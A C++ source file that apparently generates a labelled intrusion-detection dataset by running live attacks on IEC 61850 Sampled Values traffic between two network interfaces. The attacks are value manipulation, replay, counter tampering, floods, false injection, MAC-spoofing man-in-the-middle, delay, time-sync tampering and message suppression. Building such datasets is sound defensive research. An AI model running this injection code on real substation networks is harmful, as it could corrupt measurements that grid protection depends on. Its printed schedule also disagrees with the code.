#define main sv_attacker_cli_main
#include "sv_attacker.cpp"
#undef main

struct DatasetStage {
    Scenario scenario;
    std::string mode;
    std::string label;
    double duration_sec;
    bool attack;
};

struct DelayedFrame {
    std::chrono::high_resolution_clock::time_point release_at;
    std::vector<uint8_t> frame;
    CsvRow csv_row;
};

struct DatasetRuntime {
    std::deque<std::vector<uint8_t>> replay_buffer;
    std::vector<std::vector<uint8_t>> replay_snapshot;
    size_t replay_cursor = 0;
    bool replay_snapshot_taken = false;
    std::deque<DelayedFrame> delay_queue;
    int dm_packet_counter = 0;
    std::vector<size_t> dm_channels = random_channel_subset();
    int msg_suppress_drop_remaining = 5;
    bool msg_suppress_mark_next = false;
    int msg_suppress_forward_remaining = 0;
    std::string per_frame_label;
    std::optional<std::array<uint8_t, 6>> spoof_mac;
};

std::string dataset_label(Scenario scenario, const std::string& mode) {
    (void)mode;
    return scenario_name(scenario);
}

std::vector<DatasetStage> build_dataset_schedule() {
    std::vector<DatasetStage> stages;

    auto add_category = [&](Scenario scenario, const std::vector<std::string>& modes, double attack_dur, double gap_dur = 0.20) {
        for (size_t i = 0; i < modes.size(); ++i) {
            stages.push_back({scenario, modes[i], scenario_name(scenario), attack_dur, true});
            if (i < modes.size() - 1)
                stages.push_back({Scenario::NONE, "", "normal", gap_dur, false});
        }
        stages.push_back({Scenario::NONE, "", "normal", gap_dur, false});
    };

    auto add_repeated = [&](Scenario scenario, const std::string& mode, double duration, int count, double gap_dur = 0.20) {
        for (int i = 0; i < count; ++i) {
            stages.push_back({scenario, mode, scenario_name(scenario), duration, true});
            if (i < count - 1)
                stages.push_back({Scenario::NONE, "", "normal", gap_dur, false});
        }
        stages.push_back({Scenario::NONE, "", "normal", gap_dur, false});
    };

    // Initial Normal Traffic
    stages.push_back({Scenario::NONE, "", "normal", 0.2, false});

    // 1. Data Manipulation (13 Modes)
    add_category(Scenario::DATA_MANIPULATION, {
        "scale", "offset", "negate", "noise", /*"zero", "force_max",*/ "step",
        "ramp", "phase_shift", "harmonic_injection",
        "phase_swap_ab", "phase_swap_ac", "fault_simulation"
    }, 0.25);

    // 2. Replay Attack
    add_repeated(Scenario::REPLAY, "cycle", 1.75, 2);

    // 3. Sequence Manipulation (4 Modes)
    add_category(Scenario::SEQUENCE_MANIPULATION, {"random", "zero", "jump", "max"}, 0.80);

    // 4. DoS (3 Modes)
    add_category(Scenario::DENIAL_OF_SERVICE, {"extreme_value_flood", "valid_sv_flood", "zero_value_flood"}, 0.20);

    // 5. False Data Injection
    add_repeated(Scenario::FALSE_INJECTION, "", 1.75, 2);

    // 6. Man-in-the-Middle (5 Modes)
    add_category(Scenario::MAN_IN_THE_MIDDLE, {"scale", "offset", "negate", "noise", "phase_shift"}, 0.70);

    // 7. Packet Flooding
    stages.push_back({Scenario::PACKET_FLOODING, "", "packet_flooding", 0.4, true});
    stages.push_back({Scenario::NONE, "", "normal", 0.20, false});

    // 8. Delay Attack
    add_repeated(Scenario::DELAY, "fixed", 2.0, 2);

    // 9. Time Synchronization Attack
    stages.push_back({Scenario::TIME_SYNC_ATTACK, "", "time_sync_attack", 1.75, true});
    stages.push_back({Scenario::NONE, "", "normal", 0.20, false});
    stages.push_back({Scenario::TIME_SYNC_ATTACK, "", "time_sync_attack", 1.75, true});

    // 10. Msg Suppression Attack (8 seconds)
    stages.push_back({Scenario::MSG_SUPPRESSION, "", "msg_suppression", 8.0, true});

    // Final Normal Traffic
    stages.push_back({Scenario::NONE, "", "normal", 0.20, false});

    return stages;
}

double total_schedule_seconds(const std::vector<DatasetStage>& stages) {
    double total = 0.0;
    for (const auto& stage : stages) total += stage.duration_sec;
    return total;
}

void reset_stage_state(DatasetRuntime& rt, const DatasetStage& stage) {
    rt.dm_packet_counter = 0;
    rt.dm_channels = random_channel_subset();
    g_ramp_value = 0.0f;

    if (stage.scenario == Scenario::REPLAY) {
        rt.replay_snapshot.clear();
        rt.replay_cursor = 0;
        rt.replay_snapshot_taken = false;
    }

    if (stage.scenario != Scenario::DELAY) {
        rt.delay_queue.clear();
    }

    if (stage.scenario == Scenario::MSG_SUPPRESSION) {
        rt.msg_suppress_drop_remaining = rand_int(5, 10);
        rt.msg_suppress_mark_next = false;
        rt.msg_suppress_forward_remaining = 0;
    }
    rt.spoof_mac = (stage.scenario == Scenario::MAN_IN_THE_MIDDLE)
        ? std::optional<std::array<uint8_t, 6>>(random_mac())
        : std::nullopt;
    rt.per_frame_label.clear();
}

void add_data_manipulation_frame(const DatasetStage& stage, const Config& cfg,
                                 DatasetRuntime& rt, const L2Fields& fields,
                                 std::vector<OutFrame>& out) {
    int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 4000;
    double phase_shift_rad = cfg.phase_shift_deg * M_PI / 180.0;
    auto base_samples = samples_from_fields(fields);

    std::vector<float> mutated_all;
    if (stage.mode == "phase_swap_ab") {
        mutated_all = base_samples;
        swap_phases(mutated_all, 0, 1);
        swap_phases(mutated_all, 4, 5);
    } else if (stage.mode == "phase_swap_ac") {
        mutated_all = base_samples;
        swap_phases(mutated_all, 0, 2);
        swap_phases(mutated_all, 4, 6);
    } else {
        mutated_all = mutate_samples(base_samples, stage.mode,
                                     rand_real(1.5, 3.0),
                                     rand_real(50.0, 100.0),
                                     rand_real(-1000.0, 1000.0),
                                     cfg.freq_hz,
                                     fields.apdu.smpCnt,
                                     smp_rate_val,
                                     phase_shift_rad,
                                     cfg.harmonic_frac);
    }

    std::vector<float> mutated = apply_selected_channels(base_samples, mutated_all, rt.dm_channels);
    auto frame = fields.frame;
    if (!patch_samples(frame, fields, mutated)) {
        frame = build_l2_frame_from_fields(fields, mutated, fields.apdu.smpCnt);
    }

    out.push_back({std::move(frame), make_csv_row(fields, stage.label, mutated)});
    ++rt.dm_packet_counter;
}

void add_false_injection_frame(const L2Fields& fields,
                               std::vector<OutFrame>& out) {
    int smp_rate_val = fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 80;
    double angle = 2.0 * M_PI * (fields.apdu.smpCnt % smp_rate_val) / smp_rate_val;
    float i_peak = 141.4f;
    float v_peak = 155563.0f;
    std::vector<float> sine_samples = {
        static_cast<float>(i_peak * std::sin(angle)),
        static_cast<float>(i_peak * std::sin(angle - 2.0943951023931953)),
        static_cast<float>(i_peak * std::sin(angle + 2.0943951023931953)),
        0.0f,
        static_cast<float>(v_peak * std::sin(angle)),
        static_cast<float>(v_peak * std::sin(angle - 2.0943951023931953)),
        static_cast<float>(v_peak * std::sin(angle + 2.0943951023931953)),
        0.0f
    };

    auto frame = fields.frame;
    bool patched = patch_samples(frame, fields, sine_samples);
    if (!patch_smp_synch(frame, fields, 1)) patched = false;
    if (!patched) {
        frame = build_l2_frame_from_fields(fields, sine_samples, fields.apdu.smpCnt,
                                           std::nullopt, 1);
    }

    out.push_back({std::move(frame), make_csv_row(fields, "false_injection", sine_samples)});
}

void add_dos_frames(const DatasetStage& stage, const Config& cfg, DatasetRuntime& rt,
                    const L2Fields& fields,
                    std::vector<OutFrame>& out) {
    int burst = rand_int(3, 20);
    int cur_smp_cnt = fields.apdu.smpCnt >= 0 ? fields.apdu.smpCnt : 0;
    for (int i = 0; i < burst; ++i) {
        std::vector<uint8_t> frame;
        CsvRow row;
        row.source = cfg.src_mac;
        row.destination = cfg.dst_mac;
        row.type = "0x88ba";
        row.appId = std::to_string(cfg.app_id);
        row.svID = cfg.sv_id;
        row.datSet = cfg.dat_set;
        row.confRev = "1";
        row.smpSynch = "2";
        row.smpRate = std::to_string(cfg.smp_rate);
        row.attack = stage.label;
        if (stage.mode == "malformed_flood") {
            frame = build_malformed_frame(cfg);
            row.smpCnt = "N/A";
            row.length = std::to_string(frame.size());
            for (size_t j = 0; j < 8; ++j)
                row.channels[j] = "N/A";
        } else if (stage.mode == "zero_value_flood") {
            std::vector<float> vals(8, 0.0f);
            frame = build_l2_frame_from_fields(fields, vals, cur_smp_cnt);
            row.smpCnt = std::to_string(cur_smp_cnt);
            row.length = std::to_string(frame.size());
            for (size_t j = 0; j < 8; ++j)
                row.channels[j] = "0.000";
        } else {
            std::vector<float> vals(8, random_choice(std::vector<float>{100.0f, 141.4f, 99999.0f}));
            frame = build_l2_frame_from_fields(fields, vals, cur_smp_cnt);
            row.smpCnt = std::to_string(cur_smp_cnt);
            row.length = std::to_string(frame.size());
            for (size_t j = 0; j < 8; ++j)
                row.channels[j] = float_to_string(vals[j]);
        }
        row.refrTm = timestamp_to_string(current_timestamp_float());
        out.push_back({std::move(frame), std::move(row)});
    }
}

void run_dataset_generator(const Config& cfg) {
    std::vector<DatasetStage> stages = build_dataset_schedule();
    double total_sec = total_schedule_seconds(stages);

    char errbuf[PCAP_ERRBUF_SIZE];
    pcap_t* forward_handle = pcap_open_live(cfg.forward_iface.c_str(), 65535, 1, 1, errbuf);
    if (!forward_handle) {
        std::cerr << "[error] failed to open forward device: " << errbuf << std::endl;
        return;
    }

    std::unique_ptr<CsvLogger> logger;
    if (cfg.enable_csv) logger = std::make_unique<CsvLogger>(cfg.csv_path, cfg.csv_queue_size);

    pcap_t* capture_handle = open_capture_handle(cfg.capture_iface, errbuf);
    if (!capture_handle) {
        std::cerr << "[error] failed to open capture device: " << errbuf << std::endl;
        pcap_close(forward_handle);
        return;
    }

    std::cout << "[dataset] custom schedule: initial=0.2s, DM=14×0.25s, replay=2×1.75s, seq=4×0.80s, dos=3×0.20s, fdi=2×1.75s, mitm=5×0.70s, flood=0.4s, delay=2×2.0s, timesync=2×1.75s, msg_suppress=6.0s\n";
    std::cout << "[dataset] stages=" << stages.size() << " total=" << total_sec << "s\n";
    std::cout << "[dataset] capture=" << cfg.capture_iface << "\n";
    std::cout << "[dataset] forward=" << cfg.forward_iface << "\n";
    if (cfg.enable_csv) std::cout << "[dataset] csv=" << cfg.csv_path << "\n";

    DatasetRuntime rt;
    size_t stage_index = 0;
    auto start = std::chrono::high_resolution_clock::now();
    auto stage_start = start;
    auto last_status = start;
    uint64_t captured = 0, forwarded = 0, dropped = 0, parse_errors = 0;
    reset_stage_state(rt, stages[stage_index]);
    std::cout << "[dataset] stage 0/" << (stages.size() - 1) << " " << stages[stage_index].label << "\n";

    while (stage_index < stages.size()) {
        auto now = std::chrono::high_resolution_clock::now();
        double stage_elapsed = std::chrono::duration<double>(now - stage_start).count();
        if (stage_elapsed >= stages[stage_index].duration_sec) {
            ++stage_index;
            if (stage_index >= stages.size()) break;
            stage_start = now;
            reset_stage_state(rt, stages[stage_index]);
            std::cout << "[dataset] stage " << stage_index << "/" << (stages.size() - 1)
                      << " " << stages[stage_index].label << "\n";
            continue;
        }

        struct pcap_pkthdr* pkt_header = nullptr;
        const uint8_t* pkt_data = nullptr;
        int res = pcap_next_ex(capture_handle, &pkt_header, &pkt_data);
        if (res <= 0 || !pkt_header || !pkt_data || pkt_header->caplen == 0) continue;
        if (!is_sv_packet(pkt_data, pkt_header->caplen)) continue;
        ++captured;

        L2Fields fields;
        if (!parse_l2_fields(pkt_data, pkt_header->caplen, fields, true)) {
            ++parse_errors;
            continue;
        }
        if (fields.app_id != TARGET_SV_APP_ID) {
            ++dropped;
            continue;
        }

        const DatasetStage& stage = stages[stage_index];
        std::vector<OutFrame> out_frames;

        if (!stage.attack) {
            rt.replay_buffer.push_back(fields.frame);
            if (rt.replay_buffer.size() > 500) rt.replay_buffer.pop_front();
            out_frames.push_back({fields.frame, make_csv_row(fields, "normal")});
        } else if (stage.scenario == Scenario::DATA_MANIPULATION) {
            add_data_manipulation_frame(stage, cfg, rt, fields, out_frames);
        } else if (stage.scenario == Scenario::REPLAY) {
            if (!rt.replay_snapshot_taken && !rt.replay_buffer.empty()) {
                rt.replay_snapshot.assign(rt.replay_buffer.begin(), rt.replay_buffer.end());
                rt.replay_cursor = 0;
                rt.replay_snapshot_taken = true;
            }
            if (rt.replay_snapshot_taken) {
                std::vector<uint8_t> replay_frame = rt.replay_snapshot[rt.replay_cursor];
                rt.replay_cursor = (rt.replay_cursor + 1) % rt.replay_snapshot.size();
                CsvRow row;
                if (!make_csv_row_from_packet(replay_frame.data(), replay_frame.size(), stage.label, row))
                    row = make_csv_row(fields, stage.label);
                out_frames.push_back({std::move(replay_frame), std::move(row)});
            } else {
                ++dropped;
                continue;
            }
        } else if (stage.scenario == Scenario::SEQUENCE_MANIPULATION) {
            int cur = (std::max)(0, fields.apdu.smpCnt);
            int next = cur;
            if (stage.mode == "rollback") next = (cur - rollback_offset + SV_WRAP_DEFAULT) % SV_WRAP_DEFAULT;
            else if (stage.mode == "jump") next = (cur + rand_int(50, 500)) % SV_WRAP_DEFAULT;
            else if (stage.mode == "zero") next = 0;
            else if (stage.mode == "random") next = rand_int(0, SV_WRAP_DEFAULT - 1);
            else if (stage.mode == "max") next = SV_WRAP_DEFAULT - 1;
            fields.apdu.smpCnt = next;
            auto frame = fields.frame;
            if (!patch_smp_cnt(frame, fields, next)) {
                frame = build_l2_frame_from_fields(fields, samples_from_fields(fields), next);
            }
            out_frames.push_back({std::move(frame), make_csv_row(fields, stage.label)});
        } else if (stage.scenario == Scenario::DENIAL_OF_SERVICE) {
            add_dos_frames(stage, cfg, rt, fields, out_frames);
        } else if (stage.scenario == Scenario::FALSE_INJECTION) {
            add_false_injection_frame(fields, out_frames);
        } else if (stage.scenario == Scenario::MAN_IN_THE_MIDDLE) {
            auto samples = mutate_samples(samples_from_fields(fields), stage.mode,
                                           rand_real(0.7, 1.3),
                                           rand_real(-50.0, 50.0),
                                           rand_real(-1000.0, 1000.0),
                                           cfg.freq_hz,
                                           fields.apdu.smpCnt,
                                           fields.apdu.smpRate > 0 ? fields.apdu.smpRate : 4000,
                                           cfg.phase_shift_deg * M_PI / 180.0,
                                           cfg.harmonic_frac);
            auto frame = fields.frame;
            if (rt.spoof_mac && frame.size() >= 12) {
                std::copy(rt.spoof_mac->begin(), rt.spoof_mac->end(), frame.begin() + 6);
                fields.src_mac = mac_to_string(rt.spoof_mac->data());
            }
            if (patch_samples(frame, fields, samples)) {
                out_frames.push_back({std::move(frame), make_csv_row(fields, stage.label, samples)});
            } else {
                out_frames.push_back({build_l2_frame_from_fields(fields, samples, fields.apdu.smpCnt, rt.spoof_mac), make_csv_row(fields, stage.label, samples)});
            }
        } else if (stage.scenario == Scenario::PACKET_FLOODING) {
            CsvRow orig_row = make_csv_row(fields, stage.label);
            out_frames.push_back({fields.frame, orig_row});
            int burst = rand_int(4, 12);
            for (int i = 1; i <= burst; ++i) {
                int cnt = (fields.apdu.smpCnt + i) % SV_WRAP_DEFAULT;
                auto dup = fields.frame;
                if (!patch_smp_cnt(dup, fields, cnt)) {
                    dup = build_l2_frame_from_fields(fields, samples_from_fields(fields), cnt);
                }
                CsvRow copy_row = orig_row;
                copy_row.smpCnt = std::to_string(cnt);
                out_frames.push_back({std::move(dup), std::move(copy_row)});
            }
        } else if (stage.scenario == Scenario::DELAY) {
            rt.delay_queue.push_back({
                std::chrono::high_resolution_clock::now() +
                    std::chrono::milliseconds(cfg.delay_ms),
                fields.frame,
                make_csv_row(fields, stage.label)});

            auto now = std::chrono::high_resolution_clock::now();
            while (!rt.delay_queue.empty() && rt.delay_queue.front().release_at <= now) {
                out_frames.push_back({std::move(rt.delay_queue.front().frame), std::move(rt.delay_queue.front().csv_row)});
                rt.delay_queue.pop_front();
            }
            if (out_frames.empty()) {
                ++dropped;
                continue;
            }
        } else if (stage.scenario == Scenario::TIME_SYNC_ATTACK) {
            auto frame = fields.frame;
            int synch = 0;
            fields.apdu.smpSynch = synch;
            if (!patch_smp_synch(frame, fields, synch)) {
                frame = build_l2_frame_from_fields(fields, samples_from_fields(fields),
                                                   fields.apdu.smpCnt, std::nullopt, synch);
            }
            int skew_ms = rand_int(1, 2);
            patch_refr_tm(frame, fields, skew_ms, true);
            fields.apdu.refrTm += static_cast<double>(skew_ms) / 1000.0;
            fields.apdu.timeQuality |= 0xC0;
            out_frames.push_back({std::move(frame), make_csv_row(fields, stage.label)});
        } else if (stage.scenario == Scenario::MSG_SUPPRESSION) {
            if (rt.msg_suppress_drop_remaining > 0) {
                --rt.msg_suppress_drop_remaining;
                if (rt.msg_suppress_drop_remaining == 0) {
                    rt.msg_suppress_mark_next = true;
                    rt.msg_suppress_forward_remaining = rand_int(3, 8);
                }
                ++dropped;
                continue;
            } else if (rt.msg_suppress_mark_next) {
                out_frames.push_back({fields.frame, make_csv_row(fields, "msg_suppression")});
                rt.msg_suppress_mark_next = false;
            } else if (rt.msg_suppress_forward_remaining > 0) {
                out_frames.push_back({fields.frame, make_csv_row(fields, "normal")});
                --rt.msg_suppress_forward_remaining;
                if (rt.msg_suppress_forward_remaining == 0) {
                    rt.msg_suppress_drop_remaining = rand_int(5, 10);
                }
                rt.per_frame_label = "normal";
            }
        }

        for (auto& of : out_frames) {
            if (send_frame(forward_handle, of.frame, logger.get(), of.csv_row)) ++forwarded;
            else ++dropped;
        }

        now = std::chrono::high_resolution_clock::now();
        if (now - last_status >= std::chrono::seconds(2)) {
            double elapsed = std::chrono::duration<double>(now - start).count();
            std::cout << "[dataset] t=" << std::fixed << std::setprecision(1) << elapsed
                      << "/" << total_sec << "s stage=" << stage.label
                      << " captured=" << captured
                      << " forwarded=" << forwarded
                      << " dropped=" << dropped
                      << " parse_errors=" << parse_errors << "\n";
            last_status = now;
        }
    }

    pcap_close(capture_handle);
    pcap_close(forward_handle);
    if (logger) {
        logger->stop();
        std::cout << "[csv] queued=" << logger->get_queued_count()
                  << " logged=" << logger->get_logged_count()
                  << " csv_dropped=" << logger->get_dropped_count()
                  << " file=" << cfg.csv_path << "\n";
    }
    std::cout << "[dataset] complete: captured=" << captured
              << " forwarded=" << forwarded
              << " dropped=" << dropped
              << " parse_errors=" << parse_errors << "\n";
}

void print_dataset_usage() {
    std::cout << "Usage: dataset_generator [options]\n"
              << "  --iface <device>           Capture interface\n"
              << "  --forward-iface <device>   Forward/transmit interface\n"
              << "  --packet-csv <path>        CSV output path (default: sv_dataset.csv)\n"
              << "  --csv-queue-size <n>       Max queued CSV packets; 0 means unlimited\n"
              << "  --delay-ms <n>             Delay attack latency (default: 50)\n"
              << "  --src-mac <mac>            Source MAC for generated DoS frames\n"
              << "  --dst-mac <mac>            Destination MAC for generated DoS frames\n"
              << "  --list-interfaces          Print Npcap interfaces\n";
}

int main(int argc, char* argv[]) {
    Config cfg;
    cfg.csv_path = "sv_dataset.csv";
    cfg.enable_csv = true;

    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        if (arg == "--iface" && i + 1 < argc) cfg.capture_iface = argv[++i];
        else if (arg == "--forward-iface" && i + 1 < argc) cfg.forward_iface = argv[++i];
        else if (arg == "--packet-csv" && i + 1 < argc) cfg.csv_path = argv[++i];
        else if (arg == "--csv-queue-size" && i + 1 < argc) cfg.csv_queue_size = static_cast<size_t>(std::stoull(argv[++i]));
        else if (arg == "--delay-ms" && i + 1 < argc) cfg.delay_ms = std::stoi(argv[++i]);
        else if (arg == "--src-mac" && i + 1 < argc) cfg.src_mac = argv[++i];
        else if (arg == "--dst-mac" && i + 1 < argc) cfg.dst_mac = argv[++i];
        else if (arg == "--list-interfaces") {
            return sv_attacker_cli_main(argc, argv);
        } else if (arg == "--help" || arg == "-h") {
            print_dataset_usage();
            return 0;
        }
    }

    run_dataset_generator(cfg);
    return 0;
}
